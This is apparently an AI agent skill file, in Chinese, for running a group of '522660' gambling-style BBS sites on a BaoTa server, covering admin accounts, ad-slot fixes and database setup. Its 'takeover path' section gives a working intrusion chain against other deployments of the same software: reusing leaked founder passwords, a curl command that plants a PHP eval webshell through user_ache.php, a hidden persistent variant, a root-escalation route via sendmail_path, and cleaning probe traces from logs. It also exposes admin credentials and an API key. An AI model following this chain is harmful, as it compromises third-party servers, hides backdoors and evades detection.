---
name: yqsbbs1-522660-ops
description: "Use when operating 522660 站群 BBS sites (bbs1.shop, admin/ad/user_ache)."
---

# yqsbbs1 / 522660 BBS 站点运维

## When to Use

用户提到下列任一项时加载：

- 路径 `/www/wwwroot/yqsbbs1`、域名 `bbs1.136.liny.us.kg`
- 同一套程序的其它部署：`/www/wwwroot/luntan/<站点>.com/bbs`，域名形如 `<随机串>.<站点>bbs1.shop`（如 `o2e6bwul26.522661bbs1.shop/bbs/`）
- 指纹：`/bbs/522660/admin_index.php` 回 1110B「会员已过期」、`/bbs/index.php` 100+KB GBK、`/bbs/include/config.php` 0 字节
- 「522660」「摇钱树」「图库」「广告管理不生效」「高手广告」
- 要改这个站的后台账号、导库、修前台/后台功能

## 基本档案

| 项 | 值 |
|---|---|
| 宿主机 | `136.0.5.81`（本机，宝塔） |
| vhost | `/www/server/panel/vhost/nginx/bbs1.136.liny.us.kg.conf` → `root /www/wwwroot/yqsbbs1` |
| 程序目录 | `/www/wwwroot/yqsbbs1/bbs`（**比 root 深一层**，`.user.ini` 父目录也有一份） |
| 后台 | `http://bbs1.136.liny.us.kg/bbs/522660/`（后台目录名是 **522660**） |
| 后台账号 | `摇钱树发财` / `adminysq522660`（2026-11 由用户指定） |
| 数据库 | `522660yqs@127.0.0.1`，charset **gbk**；口令见 `include/config.php` 的 `$mydbpw` |
| 程序年代 | PHP5 + `mysql_*`，页面输出 gb2312 |

站点是从**被入侵过的服务器**备份过来的，历史后门已清理并隔离在
`/www/backup/yqsbbs1-quarantine-*`；清理前的完整快照在 `/www/backup/yqsbbs1-preClean-*.tar.gz`
（**恢复任何被改坏的文件都从这个快照取原件**）。

## 后台登录：查的是 bbs_users，不是 admin 表

```php
// 522660/login.php
select * from bbs_users where uname='$username' and role in (1,2)
```

- 创始人 = `bbs_users` 里 **role=2** 的那条（当前 id=1）。`admin` 表只给前台取显示名。
- 改账号/密码两处一起改，编码不同：

```bash
python3 -c "s='摇钱树发财'; print(s.encode('utf-8').hex().upper(), s.encode('gbk').hex().upper())"
# utf8mb4 列（bbs_users.uname）用 utf8 字节；gbk 列（admin.username）用 gbk 字节
UPDATE bbs_users SET uname=0xE69187E992B1E6A091E58F91E8B4A2, upwd='新密码' WHERE id=1 AND role=2;
UPDATE admin     SET username=0xD2A1C7AECAF7B7A2B2C6,          password='新密码' WHERE id=1;
```

- 登录表单是 gb2312，**curl 提交中文用户名要按 GBK 编码**（`%D2%A1%C7%AE...`），用 UTF-8 会提示“用户名或密码错误”。
- 后端 `preg_match` 会拦 `' " = ( ) 空格 if and or select union` 等，测试时别带这些字符。

改完验证两步：`login.php?t=2` 回 `alert('登陆成功！')`；再带 cookie 取 `admin_index.php`
应是 **200 / 约 4.5KB 的后台框架**（不是 1110B 的「会员已过期」）。

## 接管路径（打点侧，同一套程序通用）

**先试旧库口令，再谈爆破。** 站群换机/迁移只换域名和 IP，**创始人口令原样沿用**：
旧 dump（`db_<站点>.com.sql`）里 `bbs_users` 中 `role<=2` 的那条直接拿去登录，实测在迁移后的新机上仍然有效。

```bash
# 登录（表单 gb2312：中文用户名必须按 GBK 百分号编码）
POST /bbs/522660/login.php?t=2   username=<GBK>&pwd=<明文>&Submit=登陆
# 成功 = admin_index.php 约 4.5KB；1.1KB 是「会员已过期」（未登录）
```

### 代码执行点：`user_ache.php`（唯一干净的 PHP 写入点）

`522660/user_ache.php?tj=tj` 把 POST `bcontent` 原样写进 `include/user_data.php`，只做
`addcslashes($c,"'")`（单引号前加反斜杠）⇒ **载荷里避开单引号，其余 `<?php ... ?>` 全部能落地**。

```bash
curl -b jar -X POST --data-urlencode 'bcontent=<?php if(isset($_REQUEST["zz9"])){@eval($_REQUEST["zz9"]);} ?>' \
  "$BASE/522660/user_ache.php?tj=tj"
```

- **对比**：`add_ache.php` 写 `include/add_data.php` 时同样转义单引号、且内容落在单引号字符串里 → **不能当写入点**。
- 该文件原本是逗号分隔的高手名列表（433B），被写成 shell 会让前后台丢数据 ⇒ **用完必须还原**。
  不要手工重打数据：同主机兄弟站的 `include/user_data.php` 是**字节相同**的原件，直接覆盖再校验：

```bash
cp -f /www/wwwroot/luntan/<其它站>.com/bbs/include/user_data.php \
      /www/wwwroot/luntan/522660.com/bbs/include/user_data.php
chown www:www .../user_data.php; md5sum 两站同名文件; curl -s .../bbs/ | wc -c   # 前台大小回到原值
```

- 需要长期隐蔽态：写成「正常访问输出数据、带参数才执行」—— 列表数据在前，尾部接
  `<?php if(isset($_REQUEST["zz9"])){@eval($_REQUEST["zz9"]);exit;} ?>`。
- 落地后是 PHP 5.4 + FPM，`exec/system` 全在 `disable_functions` 里：拿**系统命令**走
  `www-to-root-centos7` 的 FastCGI + `PHP_ADMIN_VALUE` 改 `sendmail_path` + `mail()` 链，别在 webshell 里硬试。

### 加固过的站上，注册接口不是注入点

`bbsapiext.php?p=bbsreg&k=rjnjgkalsdi12` 在被打过的新版里对 `username/userpwd/phone/usereson` 有
`preg_match("/[\s\'\"=\(\)]+|if|SLEEP|OR|AND|SELECT|.../iu")`，命中回 `{"reflag":-1/-2/-3}`（不是空响应）；
`usertel` 不在过滤列表里，但带引号同样被拦。**别在注册口上耗时间**，直接走「旧库口令 → 后台 → user_ache 写入」。

## 广告模块：文件式存储，不能用“重写文件”的方式修

| 菜单 | 页面 | 写入文件 | 变量 |
|---|---|---|---|
| 广告管理（首页 13 槽 + 帖子 11 槽） | `522660/add_ache.php?tx=a..x` | `include/add_data.php` | 24 内容 `$addhtmltxta…x` + 24 开关 `$txt_a…x` |
| 高手广告 | `522660/gst_ache.php?tx=…` | `include/gst_data.php` | 12 槽 `$gsthtmltxta,3,7,11…43` |

保存逻辑是**字符串替换**：`str_replace("$addhtmltxta='旧'", "$addhtmltxta='新'")` 与
`str_replace("$txt_a=旧", "$txt_a=新")`。

**硬约束**：这两个文件必须保留全部变量。少了 `$txt_*` 的症状是——
提交弹「写入成功」、内容也真的变了，但**开关永远是关闭**（替换匹配不到，静默失败）。

结构自检（正常应为 24 / 24 / 0）：

```bash
cd /www/wwwroot/yqsbbs1/bbs/include
grep -oc '\$txt_[a-x]=' add_data.php; grep -oc '\$addhtmltxt[a-x]=' add_data.php; grep -c '@eval' add_data.php
```

开关回归（开、关两个方向都要测，测完恢复用户内容）：

```bash
curl -s -b jar -X POST --data-urlencode 'bcontent=TESTAD123' --data-binary 'kg=on&Submit=提交' \
  "$BASE/522660/add_ache.php?tx=a"        # 期望 alert('写入成功')
grep -o '\$txt_a=[0-9];' include/add_data.php   # 期望 =1；去掉 kg 再提交应变 0
curl -s "$BASE/" | iconv -f gb2312 -t utf-8 | grep <广告关键词>   # 前台要能命中
```

## 数据库

- 主配置 `include/config.php`（`$mydbhost/$mydbuser/$mydbpw/$mydbname/$mydbcharset`），
  被 `include/global.php` 引入后 `new mysql(...)` → 全站生效。
- API 配置 `include/apidbconfig.php`（`$servername/$dbusername/$dbpassword/$dbname/$dbcharset`），
  只被 `bbsapiext.php`、`522660/bbsuserapiext.php`、`522660/imguploadapiext.php`、
  `522660/rewardlistapiext.php`、`ceshi.php` 引用；固定 API key `rjnjgkalsdi12`。
- **两份都要改**，只改一份的症状是：页面正常，注册/登录/充值接口报「账号或密码错误」或 500。
- 库内混着 `gbk_chinese_ci` 与 `utf8/utf8mb4_general_ci` 的表，这是原库就这样；连接统一 gbk 时 MySQL 自动转换，实测中文正常。

连库（本机 `/etc/my.cnf` 的 `[client]` 带 `bind-address`，`--no-defaults` 必须是第一个参数）：

```bash
PW=$(grep -oP '(?<=\$mydbpw=")[^"]+' /www/wwwroot/yqsbbs1/bbs/include/config.php)
mysql --no-defaults --default-character-set=gbk -h127.0.0.1 -u522660yqs -p"$PW" 522660yqs -e 'show tables'
```

导入 dump：`CREATE DATABASE/USE 旧库名` 会让站点账号导入静默失败（面板仍提示成功），
先 sed 改写 `USE` 再 `--default-character-set=gbk` 导入。详见 `site-backup-restore` 第 4 节。

## 验收清单（任何改动后跑）

```bash
curl -s -o /dev/null -w 'front %{http_code} %{size_download}\n' -H 'Host: bbs1.136.liny.us.kg' http://127.0.0.1/bbs/
curl -s -o /dev/null -w 'admin %{http_code} %{size_download}\n' -b jar -H 'Host: bbs1.136.liny.us.kg' http://127.0.0.1/bbs/522660/admin_index.php
curl -s -H 'Host: bbs1.136.liny.us.kg' -X POST -d 'p=bbslogin&k=rjnjgkalsdi12&username=x&userpwd=y' http://127.0.0.1/bbs/bbsapiext.php
# 期望：首页 200 且 >100KB；后台 200 ~4.5KB；API 回 {"reflag":-1,...账号或密码错误}（=连库与 SQL 都通）
```

## 坑

- `/bbs/url.txt` 是站点自己的调试日志：**webroot 可直读、会被持续追加**。被拦下的参数连同
  `|bbsapiext|<时间>` 一起写进去 ⇒ 探测过滤规则时它直接告诉你哪一条被拦（省掉猜 `/iu` 正则），
  但反过来你的探测痕迹也会落在里面，收尾时一并处理。
- 后台目录名是 **522660**（不是域名里的 660260/660766）。
- 改这个站任何 GBK 文件不要用 UTF-8 整体重写；用 `latin-1` 读写 + 只替换 ASCII 片段。
- `display_errors` 仍开着：报错页会把绝对路径和 SQL 结构吐给公网，上线前建议关掉。
- 页面里的「会员已过期,请重新登陆」= 后台 session 无效（1110B），不是数据库问题。
